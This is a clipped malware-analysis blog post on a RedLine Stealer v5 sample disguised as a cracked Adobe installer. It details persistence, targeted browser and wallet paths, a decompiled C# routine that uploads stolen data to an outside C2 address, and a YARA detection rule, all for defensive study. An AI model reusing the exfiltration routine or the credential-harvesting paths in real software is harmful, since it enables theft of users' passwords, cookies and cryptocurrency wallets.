---
title: RedLine Stealer v5 — Credential Harvesting via Fake Software Installers
source: https://0xblack.dev/research/redline-v5-credential-harvesting/
source_host: 0xblack.dev
clip_date: 2026-12-21T10:45:16+08:00
trace_id: 50286c24-63a9-4331-bc40-32fba0bc21ae
content_hash: d9de08bcd45747811316755bfa933c865cc27e01ab0584b3fe0f846691731d1f
status: synced
tags: []
series: null
feed_source: 0xblack·恶意软件逆向
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43d75244-d011-81ec-86fc-e9a103d509f3
ioc: null
---

Static and dynamic breakdown of a ConfuserEx-packed RedLine build distributed as a cracked installer: config extraction, exfiltration path, and indicators.

## Executive Summary

RedLine Stealer v5 is a commodity credential-harvesting malware distributed through malvertising campaigns promoting fake software installers (notably cracked games and productivity tools). Upon execution, it extracts browser-saved passwords, cookies, cryptocurrency wallets, and Discord tokens before exfiltrating them to a C2 panel. This sample was built using the leaked RedLine builder and sold as MaaS (Malware-as-a-Service).

## Sample Information

| Field | Value |
| --- | --- |
| File Name | `AdobeInstaller_crack.exe` |
| File Type | PE32 executable (GUI) |
| Size | 612 KB |
| Compiler | .NET 4.8 |
| Packer | ConfuserEx (obfuscation) |
| First Seen | 2025-03-10 (VirusTotal) |
| VT Score | 47 / 72 |

## Static Analysis

DIE (Detect-It-Easy) identified the sample as a.NET assembly with ConfuserEx obfuscation applied. PE-bear showed no obvious packing but the import table was minimal and consistent with.NET managed code.

Running `strings` revealed several interesting artifacts after de-obfuscating with de4dot:

text

```text
gate.php
RDL_MUTEX_5Xk2pQ
SOFTWARE\Microsoft\Windows\CurrentVersion\Run
SELECT * FROM Win32_ComputerSystem
SELECT * FROM Win32_VideoController
\Google\Chrome\User Data\Default\Login Data
\Mozilla\Firefox\Profiles\
wallet.dat
```

The C2 URL was stored XOR-encoded with key `0x4A` and decoded at runtime.

## Dynamic Analysis

Executed inside a Windows 10 VM with FakeNet-NG intercepting traffic and Procmon logging all activity.

### Filesystem Activity

-   Copied itself to `%APPDATA%\WindowsServices\svchost32.exe`
-   Queried and staged browser databases to `%TEMP%\RDL_tmp\`
-   Deleted temp folder after successful exfiltration

### Registry Activity

-   Created persistence key: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` → `svchost32`

### Network Activity

After a 3-second sleep (likely sandbox evasion), the sample sent an HTTP POST to `185.220.101[.]47/gate.php` with a zipped payload containing:

-   `passwords.txt` — browser credentials
-   `cookies.json` — session cookies
-   `system_info.txt` — hostname, GPU, installed AV
-   `wallets/` — any `.dat` files found

Traffic was unencrypted HTTP, making it easy to inspect with Wireshark.

## Code Analysis

After de-obfuscating with **de4dot**, the main stealer logic was clear. Key functions:

**Browser credential extraction**— uses SQLite to directly query `Login Data` from Chromium-based browsers. Passwords are decrypted using `CryptUnprotectData` (DPAPI).

**Crypto wallet scan**— enumerates `%APPDATA%` for known wallet paths (Exodus, Electrum, MetaMask extension storage).

**Anti-analysis checks**— checks `GetTickCount()` delta and presence of common VM artifacts (VBOX registry keys, `vmtoolsd.exe` process).

csharp

```csharp
// Decompiled: C2 communication
private static void SendReport(string zipPath) {
    var client = new WebClient();
    client.Headers.Add("User-Agent", "Mozilla/5.0");
    client.UploadFile("http://185.220.101[.]47/gate.php", zipPath);
}
```

## YARA Rule

yara

```fallback
rule RedLine_v5_ConfuserEx {
    meta:
        description = "Detects RedLine Stealer v5 with ConfuserEx obfuscation"
        author      = "analyst.lab"
        date        = "2025-03-18"
        severity    = "critical"

    strings:
        $mutex   = "RDL_MUTEX_" ascii wide
        $gate    = "gate.php" ascii wide
        $tmp_dir = "RDL_tmp" ascii wide
        $confuse = { 72 2A 00 00 70 }  // ConfuserEx runtime marker

    condition:
        uint16(0) == 0x5A4D and
        2 of ($mutex, $gate, $tmp_dir) and
        $confuse
}
```

## Conclusion

This RedLine v5 sample is a textbook commodity stealer — cheap to deploy, effective against average users, and trivial for defenders to detect once signatures exist. The ConfuserEx obfuscation is superficial and de4dot removes it completely. The unencrypted C2 channel is an operational security failure that makes traffic detection straightforward with a simple Snort rule.

The use of fake Adobe installers as a delivery vector points to a low-sophistication threat actor targeting home users, gamers, and piracy communities.

## References

-   [VirusTotal Report](https://www.virustotal.com/gui/file/e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855)
-   [RedLine Stealer — malpedia](https://malpedia.caad.fkie.fraunhofer.de/details/win.redline_stealer)
-   [MITRE ATT&CK T1555.003](https://attack.mitre.org/techniques/T1555/003/)
-   [de4dot —.NET deobfuscator](https://github.com/de4dot/de4dot)

∎
